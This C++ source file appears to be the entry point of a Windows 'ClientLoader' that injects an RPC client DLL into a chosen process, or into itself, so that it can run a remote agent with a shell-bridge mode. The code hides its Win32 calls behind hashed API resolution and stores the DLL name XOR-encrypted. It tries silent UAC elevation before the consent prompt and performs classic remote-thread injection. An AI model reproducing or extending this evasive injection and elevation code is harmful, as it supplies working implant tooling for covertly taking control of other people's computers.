#include <Windows.h>

#include <cstring>
#include <cwchar>
#include <cwctype>
#include <iostream>
#include <iterator>
#include <string>

#include "api_resolver.h"
#include "client_loader_options.h"
#include "diag_log.h"
#include "injector.h"
#include "obfuscated_string.h"
#include "rpc_client_config.h"
#include "shell_bridge.h"
#include "uac.h"

using namespace rpc::api;

#pragma comment(lib, "advapi32.lib")

namespace {

char kEncryptedDllPath[] = {
    0x08, 0x2A, 0x39, 0x19, 0x36, 0x33, 0x3F, 0x34,
    0x2E, 0x74, 0x3E, 0x36, 0x36, 0x5A, 0x00
};

bool BuildDllPath(char* dllName, size_t dllNameCapacity, wchar_t* dllPath, size_t dllPathCapacity) {
    const size_t dllNameLength = std::strlen(dllName);
    if (dllNameLength + 1 >= dllNameCapacity || dllNameLength + 1 > 32) {
        return false;
    }

    wchar_t executablePath[MAX_PATH * 2]{};
    const auto getModuleFileNameW =
        Resolve<decltype(&GetModuleFileNameW)>(H_GetModuleFileNameW);
    if (getModuleFileNameW == nullptr) {
        return false;
    }

    const DWORD executableLength = getModuleFileNameW(
        nullptr,
        executablePath,
        static_cast<DWORD>(std::size(executablePath)));
    if (executableLength == 0 || executableLength >= std::size(executablePath)) {
        return false;
    }

    wchar_t* separator = std::wcsrchr(executablePath, L'\\');
    if (separator == nullptr) {
        return false;
    }
    *(separator + 1) = L'\0';

    wchar_t wideDllName[32]{};
    for (size_t index = 0; index <= dllNameLength; ++index) {
        wideDllName[index] = static_cast<wchar_t>(
            static_cast<unsigned char>(dllName[index]));
    }

    const int written = swprintf_s(dllPath, dllPathCapacity, L"%s%s", executablePath, wideDllName);
    SecureZeroMemory(wideDllName, sizeof(wideDllName));
    return written > 0;
}

bool BuildTargetProcessName(
    const std::string& name,
    std::wstring& result) {
    const auto multiByteToWideChar =
        Resolve<decltype(&MultiByteToWideChar)>(H_MultiByteToWideChar);
    if (multiByteToWideChar == nullptr || name.empty()) {
        return false;
    }

    const int length = multiByteToWideChar(
        CP_UTF8,
        MB_ERR_INVALID_CHARS,
        name.data(),
        static_cast<int>(name.size()),
        nullptr,
        0);
    if (length <= 0) {
        return false;
    }
    result.resize(static_cast<std::size_t>(length));
    return multiByteToWideChar(
        CP_UTF8,
        MB_ERR_INVALID_CHARS,
        name.data(),
        static_cast<int>(name.size()),
        result.data(),
        length) == length;
}

void WaitForExitPrompt() {
    DEBUG_LOG("Press Enter to exit...\n");
    (void)std::cin.get();
}

bool IsProcessElevated() {
    const auto getCurrentProcess =
        Resolve<decltype(&GetCurrentProcess)>(H_GetCurrentProcess);
    const auto openProcessToken =
        Resolve<decltype(&OpenProcessToken)>(H_OpenProcessToken);
    const auto getTokenInformation =
        Resolve<decltype(&GetTokenInformation)>(H_GetTokenInformation);
    const auto closeHandle =
        Resolve<decltype(&CloseHandle)>(H_CloseHandle);
    if (getCurrentProcess == nullptr ||
        openProcessToken == nullptr ||
        getTokenInformation == nullptr ||
        closeHandle == nullptr) {
        return false;
    }

    HANDLE token = nullptr;
    TOKEN_ELEVATION elevation{};
    DWORD returned = 0;
    if (!openProcessToken(getCurrentProcess(), TOKEN_QUERY, &token)) {
        return false;
    }

    const BOOL queried = getTokenInformation(
        token,
        TokenElevation,
        &elevation,
        sizeof(elevation),
        &returned);
    closeHandle(token);
    return queried != FALSE && elevation.TokenIsElevated != 0;
}

const char* InjectionStatusName(InjectionStatus status) {
    switch (status) {
    case InjectionStatus::Success:
        return "success";
    case InjectionStatus::TargetNotFound:
        return "target_not_found";
    case InjectionStatus::ConfigurationFailed:
        return "configuration_failed";
    case InjectionStatus::AccessDenied:
        return "access_denied";
    case InjectionStatus::OpenProcessFailed:
        return "open_process_failed";
    case InjectionStatus::AllocationFailed:
        return "allocation_failed";
    case InjectionStatus::WriteFailed:
        return "write_failed";
    case InjectionStatus::ThreadFailed:
        return "thread_failed";
    }
    return "unknown";
}

const wchar_t* FindForwardedArguments() {
    const auto getCommandLineW =
        Resolve<decltype(&GetCommandLineW)>(H_GetCommandLineW);
    if (getCommandLineW == nullptr) {
        return L"";
    }

    const wchar_t* cursor = getCommandLineW();
    if (cursor == nullptr || *cursor == L'\0') {
        return L"";
    }

    if (*cursor == L'"') {
        ++cursor;
        while (*cursor != L'\0' && *cursor != L'"') {
            ++cursor;
        }
        if (*cursor == L'"') {
            ++cursor;
        }
    } else {
        while (*cursor != L'\0' && !std::iswspace(*cursor)) {
            ++cursor;
        }
    }

    while (*cursor != L'\0' && std::iswspace(*cursor)) {
        ++cursor;
    }
    return cursor;
}

}  // namespace

int main(int argc, char** argv) {
    if (argc == 2 && std::strcmp(argv[1], "--shell-bridge") == 0) {
        if (!Initialize()) {
            DEBUG_ERROR("stage=shell_bridge_api_init result=failed\n");
            return 1;
        }
        return RunShellBridge();
    }

    ClientLoaderOptions options;
    std::string optionError;
    if (!ParseClientLoaderOptions(argc, argv, options, optionError)) {
        DEBUG_ERROR(optionError, "\n\n");
        PrintClientLoaderUsage();
        return 1;
    }
    if (options.showHelp) {
        PrintClientLoaderUsage();
        return 0;
    }

    // Complete initialization happens outside DllMain and before any call
    // whose Win32 entry point came from the hash table.
    if (!Initialize()) {
        DEBUG_ERROR("stage=api_init result=failed\n");
        DEBUG_ERROR("Init failed\n");
        WaitForExitPrompt();
        return 1;
    }
    DEBUG_LOG("stage=api_init result=ok\n");

    const auto getCurrentProcessId =
        Resolve<decltype(&GetCurrentProcessId)>(H_GetCurrentProcessId);
    const DWORD currentProcessId =
        getCurrentProcessId != nullptr ? getCurrentProcessId() : 0;
    const bool elevated = IsProcessElevated();
    DEBUG_LOG(
        "stage=process_start pid=",
        currentProcessId,
        " elevated=",
        elevated ? 1 : 0,
        '\n');

    // Entry elevation: silent methods first, then the standard UAC consent
    // prompt. The elevated instance is verified to exist before this process
    // exits, so a cancelled or no-op elevation continues here with the
    // current token instead of leaving nothing behind.
    if (options.requestElevation && !elevated) {
        const ElevationResult elevation = EnsureElevatedForInjection(
            FindForwardedArguments());
        DEBUG_LOG(
            "stage=elevate_request result=",
            static_cast<int>(elevation),
            '\n');
        if (elevation == ElevationResult::RelaunchedElevated) {
            return 0;
        }
        DEBUG_ERROR("Elevation unavailable; continuing with the current token.\n");
    }

    RpcClientConfig clientConfig{};
    std::string configError;
    if (!BuildRpcClientConfig(
            options.serverAddress,
            options.endpoint,
            clientConfig,
            configError)) {
        DEBUG_ERROR(configError, '\n');
        WaitForExitPrompt();
        return 1;
    }

    char dllName[32]{};
    std::memcpy(dllName, kEncryptedDllPath, sizeof(kEncryptedDllPath));
    XorDecrypt(dllName, 14);

    wchar_t dllPath[MAX_PATH * 2]{};
    if (!BuildDllPath(dllName, sizeof(dllName), dllPath, std::size(dllPath))) {
        DEBUG_ERROR("stage=dll_path result=failed\n");
        DEBUG_ERROR("Failed to build DLL path\n");
        SecureZeroMemory(dllName, sizeof(dllName));
        WaitForExitPrompt();
        return 1;
    }

    const bool selfInjection =
        options.targetProcessName.empty() &&
        !options.targetProcessId.has_value();
    std::wstring targetProcessName;
    if (!options.targetProcessName.empty() &&
        !BuildTargetProcessName(
            options.targetProcessName,
            targetProcessName)) {
        DEBUG_ERROR("stage=target_name result=failed\n");
        SecureZeroMemory(dllName, sizeof(dllName));
        SecureZeroMemory(dllPath, sizeof(dllPath));
        WaitForExitPrompt();
        return 1;
    }

    DEBUG_LOG(
        "stage=inject_begin target=",
        selfInjection
            ? "<self>"
            : options.targetProcessId
                ? "<pid>"
                : options.targetProcessName,
        " dll=",
        rpc::diagnostics::Narrow(dllPath),
        '\n');

    const auto getFileAttributesW =
        Resolve<decltype(&GetFileAttributesW)>(H_GetFileAttributesW);
    const auto getLastError =
        Resolve<decltype(&GetLastError)>(H_GetLastError);
    const DWORD dllAttributes =
        getFileAttributesW != nullptr
        ? getFileAttributesW(dllPath)
        : INVALID_FILE_ATTRIBUTES;
    if (dllAttributes == INVALID_FILE_ATTRIBUTES ||
        (dllAttributes & FILE_ATTRIBUTE_DIRECTORY) != 0) {
        const DWORD error =
            getLastError != nullptr ? getLastError() : ERROR_PROC_NOT_FOUND;
        DEBUG_ERROR(
            "stage=dll_check result=missing dll=",
            rpc::diagnostics::Narrow(dllPath),
            " error=",
            error,
            '\n');
        DEBUG_ERROR("RpcClient.dll was not found next to ClientLoader.exe.\n");
        DEBUG_ERROR("Expected: ", rpc::diagnostics::Narrow(dllPath), '\n');
        SecureZeroMemory(dllName, sizeof(dllName));
        SecureZeroMemory(dllPath, sizeof(dllPath));
        WaitForExitPrompt();
        return 1;
    }

    DWORD injectionError = 0;
    const InjectionStatus status = InjectLibraryIntoProcess(
        selfInjection
            ? nullptr
            : targetProcessName.empty()
                ? nullptr
                : targetProcessName.c_str(),
        options.targetProcessId.value_or(0),
        dllPath,
        clientConfig,
        &injectionError,
        selfInjection);
    if (status == InjectionStatus::Success) {
        DEBUG_LOG(
            "stage=inject_result status=",
            InjectionStatusName(status),
            " error=",
            injectionError,
            '\n');
    } else {
        DEBUG_ERROR(
            "stage=inject_result status=",
            InjectionStatusName(status),
            " error=",
            injectionError,
            '\n');
    }

    SecureZeroMemory(dllName, sizeof(dllName));
    SecureZeroMemory(dllPath, sizeof(dllPath));
    if (!targetProcessName.empty()) {
        SecureZeroMemory(
            targetProcessName.data(),
            targetProcessName.size() * sizeof(wchar_t));
    }
    SecureZeroMemory(&clientConfig, sizeof(clientConfig));

    if (status == InjectionStatus::Success) {
        DEBUG_LOG("Injection successful. Client agent is running.\n");
        for (;;) {
            Sleep(1000);
        }
    }

    switch (status) {
    case InjectionStatus::TargetNotFound:
        if (options.targetProcessId) {
            DEBUG_ERROR(
                "Target process ID ",
                *options.targetProcessId,
                " was not found.\n");
        } else {
            DEBUG_ERROR(
                "Target process \"",
                options.targetProcessName,
                "\" is not running.\n");
        }
        DEBUG_ERROR(
            "Start the target first, or omit --target/--pid "
            "to inject into ClientLoader itself.\n");
        break;
    case InjectionStatus::ConfigurationFailed:
        DEBUG_ERROR(
            "Could not publish RPC client configuration (error ",
            injectionError,
            ").\n");
        break;
    case InjectionStatus::AccessDenied:
        // Do not relaunch through UAC here: that was the Windows 11 failure
        // mode (the loader exited while Windows showed a consent prompt).
        // Report the real cause and let the operator decide.
        DEBUG_ERROR("Access denied while opening the target process.\n");
        DEBUG_ERROR("The target runs at a higher integrity level than this process.\n");
        DEBUG_ERROR("Start the target at the same level, or right-click ClientLoader.exe\n");
        DEBUG_ERROR("and choose \"Run as administrator\" on purpose.\n");
        break;
    case InjectionStatus::OpenProcessFailed:
        DEBUG_ERROR("OpenProcess failed (error ", injectionError, ").\n");
        break;
    case InjectionStatus::AllocationFailed:
        DEBUG_ERROR("VirtualAllocEx failed (error ", injectionError, ").\n");
        break;
    case InjectionStatus::WriteFailed:
        DEBUG_ERROR("WriteProcessMemory failed (error ", injectionError, ").\n");
        break;
    case InjectionStatus::ThreadFailed:
        DEBUG_ERROR("CreateRemoteThread failed (error ", injectionError, ").\n");
        break;
    default:
        DEBUG_ERROR("Injection failed (error ", injectionError, ").\n");
        break;
    }

    WaitForExitPrompt();
    return 1;
}
